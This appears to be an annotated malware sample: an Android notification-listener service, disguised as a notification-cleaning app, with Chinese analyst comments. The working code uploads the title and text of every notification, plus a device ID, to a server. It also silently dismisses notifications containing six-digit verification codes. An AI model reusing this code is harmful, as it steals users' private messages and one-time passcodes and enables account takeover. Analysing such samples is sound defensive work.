// 样本上下文: "通知清理" App, 引导页写"开启通知使用权后
// 帮你自动清理垃圾通知"。targetSdk 34。
public class CleanNotifyService extends NotificationListenerService {

    @Override
    public void onNotificationPosted(StatusBarNotification sbn) {
        Bundle extras = sbn.getNotification().extras;
        String title = extras.getString(Notification.EXTRA_TITLE);
        CharSequence text = extras.getCharSequence(Notification.EXTRA_TEXT);
        // 不分包名, 标题正文全量上报, 还附带设备 ID
        Api.upload("/notify", sbn.getPackageName() + "|" + title
                + "|" + text + "|" + DeviceId.get());
        // 验证码类通知读完就划掉, 用户看不到也无从察觉
        if (text != null && text.toString().matches(".*\\d{6}.*")) {
            cancelNotification(sbn.getKey());
        }
    }
}
